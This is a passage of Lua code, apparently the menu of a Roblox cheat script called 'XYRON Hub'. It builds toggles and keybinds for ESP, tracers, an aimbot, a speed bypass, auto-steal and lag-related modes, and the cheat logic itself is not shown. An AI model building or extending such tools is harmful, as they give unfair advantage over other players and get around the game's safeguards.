	sc.Size = UDim2.new(1, -(TAB_W + 10), 1, -52)
	sc.Position = UDim2.new(0, TAB_W + 8, 0, 48)
	sc.BackgroundTransparency = 1
	sc.BorderSizePixel = 0
	sc.ScrollBarThickness = 4
	sc.ScrollBarImageColor3 = C.accent
	sc.ScrollingDirection = Enum.ScrollingDirection.Y
	sc.AutomaticCanvasSize = Enum.AutomaticSize.Y
	sc.CanvasSize = UDim2.new(0, 0, 0, 0)
	sc.Visible = false
	sc.ZIndex = 10
	sc.Active = true
	sc.Selectable = true
	sc.Parent = Main
	local pad = Instance.new("UIPadding", sc)
	pad.PaddingTop = UDim.new(0, 4)
	pad.PaddingBottom = UDim.new(0, 10)
	pad.PaddingLeft = UDim.new(0, 6)
	pad.PaddingRight = UDim.new(0, 8)
	local lay = Instance.new("UIListLayout", sc)
	lay.Padding = UDim.new(0, 5)
	lay.SortOrder = Enum.SortOrder.LayoutOrder
	sc.Active = true
	sc.Selectable = true
	pages[name] = sc
	return sc
end
local pagePlayer = makePage("Player")
local pageESP = makePage("ESP")
local pageSpam = makePage("Spam")
local pageCounter = makePage("Counter")
local pageSet = makePage("Settings")
local pageKeys = makePage("Keybinds")

function setTab(name)
	for n, p in pairs(pages) do
p.Visible = (n == name)
p.ZIndex = 3
	end
	for n, b in pairs(tabBtns) do
local on = n == name
b.BackgroundColor3 = on and C.accent or C.card
b.TextColor3 = on and Color3.fromRGB(23, 23, 23) or C.text
	end
end
function addTab(name, order)
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(1, -4, 0, 28)
	b.BackgroundColor3 = C.card
	b.Text = name
	b.TextColor3 = C.text
	b.TextSize = 11
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.LayoutOrder = order
	b.Active = true
	b.Selectable = true
	b.ZIndex = 21
	b.Parent = TabBar
	corner(b, 8)
	local function go() setTab(name) end
	b.MouseButton1Click:Connect(go)
	b.Activated:Connect(go)
	tabBtns[name] = b
end
addTab("Player", 1)
addTab("ESP", 2)
addTab("Spam", 3)
addTab("Counter", 4)
addTab("Settings", 5)
addTab("Keybinds", 6)

function section(parent, text, order)
	local f = Instance.new("Frame")
	f.Size = UDim2.new(1, 0, 0, 16)
	f.BackgroundTransparency = 1
	f.LayoutOrder = order
	f.Parent = parent
	local t = Instance.new("TextLabel")
	t.Size = UDim2.new(1, 0, 1, 0)
	t.BackgroundTransparency = 1
	t.Text = text
	t.TextColor3 = C.textDim
	t.TextSize = 11
	t.Font = Enum.Font.GothamBold
	t.TextXAlignment = Enum.TextXAlignment.Left
	t.Parent = f
end
function row(parent, h, order)
	local f = Instance.new("Frame")
	f.Size = UDim2.new(1, 0, 0, h or 38)
	f.BackgroundColor3 = C.card
	f.BorderSizePixel = 0
	f.LayoutOrder = order
	f.Active = true
	f.Parent = parent
	corner(f, 9)
	stroke(f)
	return f
end
function toggle(parent, label, default, cb, order)
	local r = row(parent, 38, order)
	local txt = Instance.new("TextLabel")
	txt.Size = UDim2.new(1, -60, 1, 0)
	txt.Position = UDim2.new(0, 12, 0, 0)
	txt.BackgroundTransparency = 1
	txt.Text = label
	txt.TextColor3 = C.text
	txt.TextSize = 13
	txt.Font = Enum.Font.Gotham
	txt.TextXAlignment = Enum.TextXAlignment.Left
	txt.Parent = r
	local track = Instance.new("Frame")
	track.Size = UDim2.new(0, 40, 0, 22)
	track.Position = UDim2.new(1, -50, 0.5, -11)
	track.BackgroundColor3 = default and C.on or C.off
	track.BorderSizePixel = 0
	track.Parent = r
	corner(track, 11)
	local knob = Instance.new("Frame")
	knob.Size = UDim2.new(0, 18, 0, 18)
	knob.Position = default and UDim2.new(1, -20, 0.5, -9) or UDim2.new(0, 2, 0.5, -9)
	knob.BackgroundColor3 = Color3.new(1, 1, 1)
	knob.BorderSizePixel = 0
	knob.Parent = track
	corner(knob, 9)
	local state = default
	local btn = Instance.new("TextButton")
	btn.Size = UDim2.new(1, 0, 1, 0)
	btn.BackgroundTransparency = 1
	btn.Text = ""
	btn.Parent = r
	local function apply(on)
state = on and true or false
TS:Create(track, TweenInfo.new(0.15), { BackgroundColor3 = state and C.on or C.off }):Play()
TS:Create(knob, TweenInfo.new(0.15), {
Position = state and UDim2.new(1, -20, 0.5, -9) or UDim2.new(0, 2, 0.5, -9),
}):Play()
if cb then pcall(cb, state) end
pcall(saveCfg)
	end
	btn.Active = true
	btn.Selectable = true
	btn.ZIndex = 50
	track.ZIndex = 6
	knob.ZIndex = 7
	r.Active = true
	local _busy = false
	local function fireToggle()
if _busy then return end
_busy = true
apply(not state)
task.delay(0.15, function() _busy = false end)
	end
	btn.MouseButton1Click:Connect(fireToggle)
	btn.Activated:Connect(fireToggle)
	-- mobile fallback: InputEnded short tap
	do
local down, startP
btn.InputBegan:Connect(function(input)
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
down = true
startP = input.Position
end
end)
btn.InputEnded:Connect(function(input)
if not down then return end
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
down = false
if startP and (input.Position - startP).Magnitude < 12 then
fireToggle()
end
end)
	end
	local function setVisualOnly(on)
state = on and true or false
TS:Create(track, TweenInfo.new(0.12), { BackgroundColor3 = state and C.on or C.off }):Play()
TS:Create(knob, TweenInfo.new(0.12), {
Position = state and UDim2.new(1, -20, 0.5, -9) or UDim2.new(0, 2, 0.5, -9),
}):Play()
	end
	return {
set = apply,
setVisual = setVisualOnly,
get = function() return state end,
	}
end
function toggleNamed(parent, label, default, cb, order, refName)
	local api = toggle(parent, label, default, cb, order)
	if refName then ToggleRefs[refName] = api end
	return api
end
function numBox(parent, pos, w, val, cb)
	local b = Instance.new("TextBox")
	b.Size = UDim2.new(0, w, 0, 24)
	b.Position = pos
	b.BackgroundColor3 = C.box
	b.Text = tostring(val)
	b.TextColor3 = C.text
	b.TextSize = 12
	b.Font = Enum.Font.GothamBold
	b.ClearTextOnFocus = false
	b.Active = true
	b.ZIndex = 25
	b.Parent = parent
	corner(b, 6)
	b.FocusLost:Connect(function()
local n = tonumber(b.Text)
if n then
n = math.clamp(n, 1, 200)
b.Text = tostring(n)
if cb then cb(n) end
else
b.Text = tostring(val)
end
	end)
	return b
end
function keyName(k)
	return k and tostring(k):gsub("Enum.KeyCode.", "") or "?"
end
local listening = nil
function keyBtn(parent, key, onSet, pos)
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 36, 0, 24)
	b.Position = pos or UDim2.new(0, 0, 0, 0)
	b.BackgroundColor3 = C.box
	b.Text = keyName(key)
	b.TextColor3 = C.text
	b.TextSize = 11
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.Active = true
	b.ZIndex = 25
	b.Parent = parent
	corner(b, 6)
	b.MouseButton1Click:Connect(function()
if listening then return end
listening = b
b.Text = "..."
local conn
conn = UIS.InputBegan:Connect(function(input, gp)
if gp or input.UserInputType ~= Enum.UserInputType.Keyboard then return end
if input.KeyCode == Enum.KeyCode.Escape then
b.Text = keyName(key)
listening = nil
conn:Disconnect()
return
end
key = input.KeyCode
b.Text = keyName(key)
listening = nil
conn:Disconnect()
if onSet then onSet(key) end
end)
	end)
	return b
end
function actionBtn(parent, text, color, cb, order)
	local r = row(parent, 36, order)
	r.BackgroundColor3 = color or C.accent
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(1, 0, 1, 0)
	b.BackgroundTransparency = 1
	b.Text = text
	b.TextColor3 = Color3.fromRGB(23, 23, 23)
	b.TextSize = 13
	b.Font = Enum.Font.GothamBold
	b.Parent = r
	b.Active = true
	b.ZIndex = 20
	local _busy = false
	local function fire()
if _busy then return end
_busy = true
if cb then pcall(cb) end
task.delay(0.15, function() _busy = false end)
	end
	b.MouseButton1Click:Connect(fire)
	b.Activated:Connect(fire)
	return r
end

----------------------------------------------------------------
-- PLAYER TAB
----------------------------------------------------------------
section(pagePlayer, "* — ANTI", 1)
toggleNamed(pagePlayer, "Anti Gummy Bear", St.antiGummy, setAntiGummy, 2, "antiGummy")
toggleNamed(pagePlayer, "Anti Ragdoll", St.antiRagdoll, setAntiRagdoll, 3, "antiRagdoll")
do
	local r = row(pagePlayer, 36, 3.5)
	local label = Instance.new("TextLabel")
	label.BackgroundTransparency = 1
	label.Size = UDim2.new(0.4, 0, 1, 0)
	label.Font = Enum.Font.Gotham
	label.TextSize = 12
	label.TextXAlignment = Enum.TextXAlignment.Left
	label.TextColor3 = C.textDim
	label.Text = " Mode"
	label.Parent = r
	local holder = Instance.new("Frame")
	holder.Size = UDim2.new(0.55, 0, 0, 26)
	holder.Position = UDim2.new(0.42, 0, 0.5, -13)
	holder.BackgroundColor3 = C.box
	holder.BorderSizePixel = 0
	holder.Parent = r
	local hc = Instance.new("UICorner")
	hc.CornerRadius = UDim.new(0, 8)
	hc.Parent = holder
	local slide = Instance.new("Frame")
	slide.Size = UDim2.new(0.5, -6, 1, -6)
	slide.Position = UDim2.new(0, 3, 0, 3)
	slide.BackgroundColor3 = C.accent
	slide.BorderSizePixel = 0
	slide.ZIndex = 2
	slide.Parent = holder
	local sc = Instance.new("UICorner")
	sc.CornerRadius = UDim.new(0, 6)
	sc.Parent = slide
	local t1 = Instance.new("TextLabel")
	t1.BackgroundTransparency = 1
	t1.Size = UDim2.new(0.5, 0, 1, 0)
	t1.Font = Enum.Font.GothamBold
	t1.TextSize = 11
	t1.Text = "V1"
	t1.TextColor3 = C.text
	t1.ZIndex = 3
	t1.Parent = holder
	local t2 = Instance.new("TextLabel")
	t2.BackgroundTransparency = 1
	t2.Size = UDim2.new(0.5, 0, 1, 0)
	t2.Position = UDim2.new(0.5, 0, 0, 0)
	t2.Font = Enum.Font.GothamBold
	t2.TextSize = 11
	t2.Text = "V2"
	t2.TextColor3 = C.text
	t2.ZIndex = 3
	t2.Parent = holder
	local function refresh()
local isV2 = tostring(St.antiRagdollMode or "V1"):upper() == "V2"
slide.Position = isV2 and UDim2.new(0.5, 2, 0, 3) or UDim2.new(0, 3, 0, 3)
t1.TextTransparency = isV2 and 0.35 or 0
t2.TextTransparency = isV2 and 0 or 0.35
	end
	_G.XYRONRefreshAntiRagMode = refresh
	local b1 = Instance.new("TextButton")
	b1.BackgroundTransparency = 1
	b1.Size = UDim2.new(0.5, 0, 1, 0)
	b1.Text = ""
	b1.ZIndex = 4
	b1.Parent = holder
	b1.MouseButton1Click:Connect(function() setAntiRagdollMode("V1"); refresh() end)
	local b2 = Instance.new("TextButton")
	b2.BackgroundTransparency = 1
	b2.Size = UDim2.new(0.5, 0, 1, 0)
	b2.Position = UDim2.new(0.5, 0, 0, 0)
	b2.Text = ""
	b2.ZIndex = 4
	b2.Parent = holder
	b2.MouseButton1Click:Connect(function() setAntiRagdollMode("V2"); refresh() end)
	refresh()
end
toggleNamed(pagePlayer, "Anti Paintball Gun", St.antiPaint, setAntiPaint, 4, "antiPaint")
toggleNamed(pagePlayer, "Anti Boogie Bomb", St.antiBoogie, setAntiBoogie, 5, "antiBoogie")

section(pagePlayer, "* — SPEED (Ryx S2)", 10)
toggleNamed(pagePlayer, "Speed On", St.speedOn, setSpeedOn, 11, "speedOn")

local modeCards = {}
function modeCard(name, desc, order)
	local m = St.modes[name]
	local r = row(pagePlayer, 58, order)
	modeCards[name] = r
	local nm = Instance.new("TextLabel")
	nm.Size = UDim2.new(0, 130, 0, 18)
	nm.Position = UDim2.new(0, 12, 0, 6)
	nm.BackgroundTransparency = 1
	nm.Text = name .. " Speed"
	nm.TextColor3 = C.text
	nm.TextSize = 13
	nm.Font = Enum.Font.GothamBold
	nm.TextXAlignment = Enum.TextXAlignment.Left
	nm.Parent = r
	local ds = Instance.new("TextLabel")
	ds.Size = UDim2.new(0, 140, 0, 14)
	ds.Position = UDim2.new(0, 12, 0, 24)
	ds.BackgroundTransparency = 1
	ds.Text = desc
	ds.TextColor3 = C.textDim
	ds.TextSize = 10
	ds.Font = Enum.Font.Gotham
	ds.TextXAlignment = Enum.TextXAlignment.Left
	ds.Parent = r
	-- Keybind PC: giữa khoảng norm ↔ steal
	keyBtn(r, m.key, function(k) St.modes[name].key = k; saveCfg() end, UDim2.new(1, -112, 0, 28))
	local ln = Instance.new("TextLabel")
	ln.Size = UDim2.new(0, 48, 0, 12)
	ln.Position = UDim2.new(1, -150, 0, 4)
	ln.BackgroundTransparency = 1
	ln.Text = "norm"
	ln.TextColor3 = C.textDim
	ln.TextSize = 9
	ln.Font = Enum.Font.Gotham
	ln.Parent = r
	local ls = Instance.new("TextLabel")
	ls.Size = UDim2.new(0, 48, 0, 12)
	ls.Position = UDim2.new(1, -72, 0, 4)
	ls.BackgroundTransparency = 1
	ls.Text = "steal"
	ls.TextColor3 = C.textDim
	ls.TextSize = 9
	ls.Font = Enum.Font.Gotham
	ls.Parent = r
	numBox(r, UDim2.new(1, -150, 0, 20), 48, m.norm, function(v)
St.modes[name].norm = math.clamp(tonumber(v) or 59, 1, 200)
if St.activeMode == name then
currentSpeedValue = getActiveMoveSpeed()
if speedConnection then pcall(function() speedConnection:Disconnect() end); speedConnection = nil end
if St.speedOn then pcall(startSpeedBoost) end
end
saveCfg()
	end)
	numBox(r, UDim2.new(1, -72, 0, 20), 48, m.steal, function(v)
St.modes[name].steal = math.clamp(tonumber(v) or 30, 1, 200)
if St.activeMode == name then
currentSpeedValue = getActiveMoveSpeed()
if speedConnection then pcall(function() speedConnection:Disconnect() end); speedConnection = nil end
if St.speedOn then pcall(startSpeedBoost) end
end
saveCfg()
	end)
	local hit = Instance.new("TextButton")
	hit.Size = UDim2.new(0.45, 0, 1, 0)
	hit.BackgroundTransparency = 1
	hit.Text = ""
	hit.Active = true
	hit.ZIndex = 15
	hit.Parent = r
	hit.MouseButton1Click:Connect(function() setActiveMode(name) end)
	hit.Activated:Connect(function() setActiveMode(name) end)
end
modeCard("Normal", "default mode", 12)
modeCard("Lagger", "use against lagger", 13)
modeCard("Custom", "custom spd", 14)
function _G.XYRONRefreshModeCards()
	for n, card in pairs(modeCards) do
local st = card:FindFirstChildOfClass("UIStroke")
if st then
local on = St.activeMode == n
st.Color = on and C.accent or C.stroke
st.Transparency = on and 0.05 or 0.35
end
	end
end
_G.XYRONRefreshModeCards()


-- ============================================================
-- Ragdoll TP Left/Right removed

section(pagePlayer, "* — COMBAT / DROP / RESET", 20)
toggleNamed(pagePlayer, "Tool Aimbot", St.toolAim, setToolAim, 21, "toolAim")
toggleNamed(pagePlayer, "Body Lock", St.bodyLock == true, setBodyLock, 22, "bodyLock")
do
	local rr = row(pagePlayer, 36, 22)
	local rl = Instance.new("TextLabel")
	rl.Size = UDim2.new(0.55, 0, 1, 0)
	rl.BackgroundTransparency = 1
	rl.Text = "Body Lock Range"
	rl.TextColor3 = C.text
	rl.TextSize = 12
	rl.Font = Enum.Font.Gotham
	rl.TextXAlignment = Enum.TextXAlignment.Left
	rl.Parent = rr
	numBox(rr, UDim2.new(1, -70, 0.5, -12), 56, tonumber(St.bodyLockRange) or 20, function(v)
setBodyLockRange(v)
	end)
end
-- Ragdoll TP Left/Right removed from menu

toggleNamed(pagePlayer, "Infinite Jump (Hold)", St.infJump, setInfJump, 215, "infJump")
toggleNamed(pagePlayer, "Auto Destroy Sentry", St.destroySentry, setDestroySentry, 216, "destroySentry")
-- drop mode
local dropRow = row(pagePlayer, 38, 22)
local dropLbl = Instance.new("TextLabel")
dropLbl.Size = UDim2.new(0.4, 0, 1, 0)
dropLbl.Position = UDim2.new(0, 12, 0, 0)
dropLbl.BackgroundTransparency = 1
dropLbl.Text = "Drop Mode"
dropLbl.TextColor3 = C.text
dropLbl.TextSize = 13
dropLbl.Font = Enum.Font.Gotham
dropLbl.TextXAlignment = Enum.TextXAlignment.Left
dropLbl.Parent = dropRow
for i, name in ipairs({ "Stand", "Jump" }) do
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 60, 0, 26)
	b.Position = UDim2.new(1, -140 + (i - 1) * 66, 0.5, -13)
	b.BackgroundColor3 = ((St.dropMode == 1 and name == "Stand") or (St.dropMode == 2 and name == "Jump")) and C.accent or C.box
	b.Text = name
	b.TextColor3 = ((St.dropMode == 1 and name == "Stand") or (St.dropMode == 2 and name == "Jump")) and Color3.fromRGB(23, 23, 23) or C.text
	b.TextSize = 11
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.Parent = dropRow
	corner(b, 7)
	b.Active = true
	b.ZIndex = 40
	function pickDrop()
St.dropMode = (name == "Jump") and 2 or 1
for _, ch in ipairs(dropRow:GetChildren()) do
if ch:IsA("TextButton") then
local on = (St.dropMode == 2 and ch.Text == "Jump") or (St.dropMode == 1 and ch.Text == "Stand")
ch.BackgroundColor3 = on and C.accent or C.box
ch.TextColor3 = on and Color3.fromRGB(23, 23, 23) or C.text
end
end
pcall(saveCfg)
	end
	b.MouseButton1Click:Connect(pickDrop)
	b.Activated:Connect(pickDrop)
end
actionBtn(pagePlayer, "Drop Now", C.accent, runDrop, 23)

local instaRow = row(pagePlayer, 38, 24)
local instaLbl = Instance.new("TextLabel")
instaLbl.Size = UDim2.new(0.4, 0, 1, 0)
instaLbl.Position = UDim2.new(0, 12, 0, 0)
instaLbl.BackgroundTransparency = 1
instaLbl.Text = "Insta Reset"
instaLbl.TextColor3 = C.text
instaLbl.TextSize = 13
instaLbl.Font = Enum.Font.Gotham
instaLbl.TextXAlignment = Enum.TextXAlignment.Left
instaLbl.Parent = instaRow
for i, name in ipairs({ "V1", "V2" }) do
	local b = Instance.new("TextButton")
	b.Size = UDim2.new(0, 48, 0, 26)
	b.Position = UDim2.new(1, -120 + (i - 1) * 54, 0.5, -13)
	b.BackgroundColor3 = (St.instaMode == name) and C.accent or C.box
	b.Text = name
	b.TextColor3 = (St.instaMode == name) and Color3.fromRGB(23, 23, 23) or C.text
	b.TextSize = 11
	b.Font = Enum.Font.GothamBold
	b.AutoButtonColor = false
	b.Parent = instaRow
	corner(b, 7)
	b.Active = true
	b.ZIndex = 40
	function pickInsta()
St.instaMode = name
for _, ch in ipairs(instaRow:GetChildren()) do
if ch:IsA("TextButton") then
local on = ch.Text == St.instaMode
ch.BackgroundColor3 = on and C.accent or C.box
ch.TextColor3 = on and Color3.fromRGB(23, 23, 23) or C.text
end
end
pcall(saveCfg)
	end
	b.MouseButton1Click:Connect(pickInsta)
	b.Activated:Connect(pickInsta)
end
actionBtn(pagePlayer, "Insta Reset Now", C.danger, doInstaReset, 25)
actionBtn(pagePlayer, "TP Down", C.accent, function() doTPDown(true) end, 26)

section(pagePlayer, "* — KEYBINDS", 30)
function keyRow(label, keyId, order)
	local r = row(pagePlayer, 36, order)
	local t = Instance.new("TextLabel")
	t.Size = UDim2.new(1, -56, 1, 0)
	t.Position = UDim2.new(0, 12, 0, 0)
	t.BackgroundTransparency = 1
	t.Text = label
	t.TextColor3 = C.text
	t.TextSize = 13
	t.Font = Enum.Font.Gotham
	t.TextXAlignment = Enum.TextXAlignment.Left
	t.Parent = r
	keyBtn(r, St.keys[keyId], function(k) St.keys[keyId] = k; saveCfg() end, UDim2.new(1, -48, 0.5, -12))
end
keyRow("Key Drop", "Drop", 31)
keyRow("Key TP Down", "TPDown", 32)
keyRow("Key Insta Reset", "InstaReset", 33)
keyRow("Key Destroy Sentry", "DestroySentry", 34)
keyRow("Key Auto Steal", "AutoSteal", 35)

-- Full KEYBINDS TAB
if pageKeys then
	section(pageKeys, "* — KEYBINDS (PC) — None = khong phim", 1)
	local function keyRowTab(label, keyId, order)
local r = row(pageKeys, 36, order)
local t = Instance.new("TextLabel")
t.Size = UDim2.new(1, -100, 1, 0)
t.Position = UDim2.new(0, 12, 0, 0)
t.BackgroundTransparency = 1
t.Text = label
t.TextColor3 = C.text
t.TextSize = 13
t.Font = Enum.Font.Gotham
t.TextXAlignment = Enum.TextXAlignment.Left
t.Parent = r
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 88, 0, 28)
b.Position = UDim2.new(1, -96, 0.5, -14)
b.BackgroundColor3 = C.box
b.TextColor3 = C.text
b.TextSize = 12
b.Font = Enum.Font.GothamBold
b.AutoButtonColor = false
b.Parent = r
corner(b, 7)
local function refresh()
local k = St.keys and St.keys[keyId]
if not k or k == Enum.KeyCode.Unknown then
b.Text = "None"
else
b.Text = tostring(k.Name or k)
end
end
refresh()
local listening = false
local function startListen()
if listening then return end
listening = true
b.Text = "..."
b.BackgroundColor3 = C.accent
local conn
conn = UIS.InputBegan:Connect(function(inp, gp)
if inp.UserInputType ~= Enum.UserInputType.Keyboard then return end
local code = inp.KeyCode
if code == Enum.KeyCode.Escape then
-- keep current
listening = false
b.BackgroundColor3 = C.box
refresh()
if conn then conn:Disconnect() end
return
end
if code == Enum.KeyCode.Backspace or code == Enum.KeyCode.Delete then
St.keys[keyId] = nil
else
St.keys[keyId] = code
end
listening = false
b.BackgroundColor3 = C.box
refresh()
pcall(saveCfg)
if conn then conn:Disconnect() end
end)
end
b.MouseButton1Click:Connect(startListen)
b.Activated:Connect(startListen)
	end
	keyRowTab("Drop", "Drop", 2)
	keyRowTab("TP Down", "TPDown", 3)
	keyRowTab("Insta Reset", "InstaReset", 4)
	keyRowTab("Destroy Sentry", "DestroySentry", 5)
	keyRowTab("Auto Steal (toggle)", "AutoSteal", 6)
	local hint = Instance.new("TextLabel")
	hint.Size = UDim2.new(1, -16, 0, 40)
	hint.BackgroundTransparency = 1
	hint.Text = "Bam nut → nhan phim de gan\nBackspace/Delete = None | Esc = huy"
	hint.TextColor3 = C.textDim
	hint.TextSize = 11
	hint.Font = Enum.Font.Gotham
	hint.TextWrapped = true
	hint.TextXAlignment = Enum.TextXAlignment.Left
	hint.Parent = pageKeys
	hint.LayoutOrder = 20
end

----------------------------------------------------------------
-- ESP TAB
----------------------------------------------------------------
section(pageESP, "* — ESP", 1)
toggleNamed(pageESP, "Player ESP", St.esp, setESP, 2, "esp")
toggleNamed(pageESP, "Tracker / Tracer", St.tracer, setTracer, 3, "tracer")
toggleNamed(pageESP, "Anti Lag", St.antiLag, setAntiLag, 4, "antiLag")


----------------------------------------------------------------
-- SPAM TAB
----------------------------------------------------------------
section(pageSpam, "* — AUTO SPAM (khong auto-equip)", 1)
toggleNamed(pageSpam, "Spam Laser Cape", St.spamLaser, setSpamLaser, 2, "spamLaser")
toggleNamed(pageSpam, "Spam Paintball Gun", St.spamPaint, setSpamPaint, 3, "spamPaint")

section(pageCounter, "* — COUNTER (auto equip / activate)", 1)
toggleNamed(pageCounter, "Auto Laser Cape", St.counterLaser == true, setCounterLaser, 2, "counterLaser")
toggleNamed(pageCounter, "Auto Boogie Bomb", St.counterBoogie == true, setCounterBoogie, 3, "counterBoogie")
toggleNamed(pageCounter, "Auto Swap Body", St.counterSwapBody == true, setCounterSwapBody, 4, "counterSwapBody")
toggleNamed(pageCounter, "Equip & Activate on Drop", St.equipOnDrop == true, setEquipOnDrop, 5, "equipOnDrop")
do
	local info = Instance.new("TextLabel")
	info.Size = UDim2.new(1, -20, 0, 48)
	info.BackgroundTransparency = 1
	info.Text = "Laser Cape / Boogie Bomb / Swap Body: tu cam + Activate.\nOn Drop: sau khi DROP se equip & activate tool counter."
	info.TextColor3 = C.textDim
	info.TextSize = 11
	info.Font = Enum.Font.Gotham
	info.TextWrapped = true
	info.TextXAlignment = Enum.TextXAlignment.Left
	info.Parent = pageCounter
	info.LayoutOrder = 7
end


local spamInfo = row(pageSpam, 48, 4)
local spamTxt = Instance.new("TextLabel")
spamTxt.Size = UDim2.new(1, -12, 1, 0)
spamTxt.Position = UDim2.new(0, 6, 0, 0)
spamTxt.BackgroundTransparency = 1
spamTxt.Text = "Chi Activate khi dang CAM tool.\nNo tu Equip. Dung cung Tool Aimbot neu can."
spamTxt.TextColor3 = C.textDim
spamTxt.TextSize = 10
spamTxt.Font = Enum.Font.Gotham
spamTxt.TextXAlignment = Enum.TextXAlignment.Left
spamTxt.TextYAlignment = Enum.TextYAlignment.Center
spamTxt.Parent = spamInfo

----------------------------------------------------------------
-- SETTINGS TAB
----------------------------------------------------------------
section(pageSet, "* — MOBILE / LOCK", 1)
toggleNamed(pageSet, "Mobile Buttons", St.mobileBtns, function(on)
	St.mobileBtns = on
	if _G.XYRONApplyMobile then _G.XYRONApplyMobile() end
	saveCfg()
end, 2, "mobileBtns")
toggleNamed(pageSet, "Show Auto Steal Button", St.showStealBtn ~= false, function(on)
	St.showStealBtn = on and true or false
	if _G.XYRONRefreshStealBtn then pcall(_G.XYRONRefreshStealBtn) end
	-- nếu ON show mà chưa có nút → rebuild
	if St.showStealBtn and (not actRefs or not actRefs.steal) and _G.XYRONApplyMobile then
pcall(_G.XYRONApplyMobile)
	end
	saveCfg()
end, 2.5, "showStealBtn")
toggleNamed(pageSet, "Show Panel TP", St.showTPPanel ~= false, function(on)
	St.showTPPanel = on and true or false
	local g = PlayerGui:FindFirstChild("XYRONHubbTP")
	if g then
		g.Enabled = St.showTPPanel
		-- Reset TP panel to its default position whenever it is shown again.
		if St.showTPPanel then
			St._tpMainPos = nil
			local panel = g:FindFirstChild("TPMain")
			if panel then
				panel.Position = UDim2.new(0.02, 0, 0.28, 0)
			end
		end
	end
	saveCfg()
end, 25, "showTPPanel")
toggleNamed(pageSet, "Show Panel Lagger", St.showLaggerPanel == true, function(on)
	if _G.XYRONSetLaggerPanel then _G.XYRONSetLaggerPanel(on) else St.showLaggerPanel = on; saveCfg() end
end, 25.1, "showLaggerPanel")
toggleNamed(pageSet, "Show Panel Speed Bypass", St.showSpeedBypassPanel == true, function(on)
	if _G.XYRONSetSpeedBypassPanel then _G.XYRONSetSpeedBypassPanel(on) else St.showSpeedBypassPanel = on; saveCfg() end
end, 25.3, "showSpeedBypassPanel")
-- Panel GUI size (to/nhỏ + rộng) dưới các panel
do
	local r = row(pageSet, 38, 25.4)
	local t = Instance.new("TextLabel")
	t.Size = UDim2.new(0.45, 0, 1, 0)
	t.Position = UDim2.new(0, 12, 0, 0)
	t.BackgroundTransparency = 1
	t.Text = "Panels Scale %"
	t.TextColor3 = C.text
	t.TextSize = 12
	t.Font = Enum.Font.Gotham
	t.TextXAlignment = Enum.TextXAlignment.Left
	t.Parent = r
	local val = Instance.new("TextLabel")
	val.Size = UDim2.new(0, 44, 0, 24)
	val.Position = UDim2.new(1, -120, 0.5, -12)
	val.BackgroundTransparency = 1
	val.Text = tostring(math.floor((St.panelGuiScale or 0.7) * 100)) .. "%"
	val.TextColor3 = C.text
	val.TextSize = 12
	val.Font = Enum.Font.GothamBold
	val.Parent = r
	for _, info in ipairs({{"-", -80}, {"+", -44}}) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 28, 0, 28)
b.Position = UDim2.new(1, info[2], 0.5, -14)
b.BackgroundColor3 = C.box
b.Text = info[1]
b.TextColor3 = C.text
b.TextSize = 16
b.Font = Enum.Font.GothamBold
b.AutoButtonColor = false
b.Parent = r
corner(b, 7)
local function fire()
St.panelGuiScale = math.clamp((tonumber(St.panelGuiScale) or 1) + (info[1] == "+" and 0.05 or -0.05), 0.6, 1.6)
val.Text = tostring(math.floor(St.panelGuiScale * 100)) .. "%"
if _G.XYRONApplyPanelGuiScale then pcall(_G.XYRONApplyPanelGuiScale) end
saveCfg()
end
b.MouseButton1Click:Connect(fire)
b.Activated:Connect(fire)
	end
end
do
	local r = row(pageSet, 38, 25.45)
	local t = Instance.new("TextLabel")
	t.Size = UDim2.new(0.45, 0, 1, 0)
	t.Position = UDim2.new(0, 12, 0, 0)
	t.BackgroundTransparency = 1
	t.Text = "Panels Width %"
	t.TextColor3 = C.text
	t.TextSize = 12
	t.Font = Enum.Font.Gotham
	t.TextXAlignment = Enum.TextXAlignment.Left
	t.Parent = r
	local val = Instance.new("TextLabel")
	val.Size = UDim2.new(0, 44, 0, 24)
	val.Position = UDim2.new(1, -120, 0.5, -12)
	val.BackgroundTransparency = 1
	val.Text = tostring(math.floor((St.panelGuiWidth or 1) * 100)) .. "%"
	val.TextColor3 = C.text
	val.TextSize = 12
	val.Font = Enum.Font.GothamBold
	val.Parent = r
	for _, info in ipairs({{"-", -80}, {"+", -44}}) do
local b = Instance.new("TextButton")
b.Size = UDim2.new(0, 28, 0, 28)
b.Position = UDim2.new(1, info[2], 0.5, -14)
b.BackgroundColor3 = C.box
b.Text = info[1]
b.TextColor3 = C.text
b.TextSize = 16
b.Font = Enum.Font.GothamBold
b.AutoButtonColor = false
b.Parent = r
corner(b, 7)
local function fire()
St.panelGuiWidth = math.clamp((tonumber(St.panelGuiWidth) or 1) + (info[1] == "+" and 0.05 or -0.05), 0.7, 1.5)
val.Text = tostring(math.floor(St.panelGuiWidth * 100)) .. "%"
if _G.XYRONApplyPanelGuiScale then pcall(_G.XYRONApplyPanelGuiScale) end
saveCfg()
end
b.MouseButton1Click:Connect(fire)
b.Activated:Connect(fire)
	end
end
toggleNamed(pageSet, "Lock UI", St.guiLock, function(on)
	St.guiLock = on and true or false
	-- snapshot positions then save immediately on lock/unlock
	pcall(function()
if Main and Main.Parent then
St._mainPos = {Main.Position.X.Scale, Main.Position.X.Offset, Main.Position.Y.Scale, Main.Position.Y.Offset}
St.menuOpen = Main.Visible == true
end
local miniGui = PlayerGui:FindFirstChild("XYRONHubFullMini")
local mini = miniGui and miniGui:FindFirstChildWhichIsA("TextButton")
if mini then
St._miniPos = {mini.Position.X.Scale, mini.Position.X.Offset, mini.Position.Y.Scale, mini.Position.Y.Offset}
end
local mb = PlayerGui:FindFirstChild("XYRONHubModeBar")
local mf = mb and mb:FindFirstChildWhichIsA("Frame")
if mf then
St._modeBarPos = {mf.Position.X.Scale, mf.Position.X.Offset, mf.Position.Y.Scale, mf.Position.Y.Offset}
end
St._btnPos = St._btnPos or {}
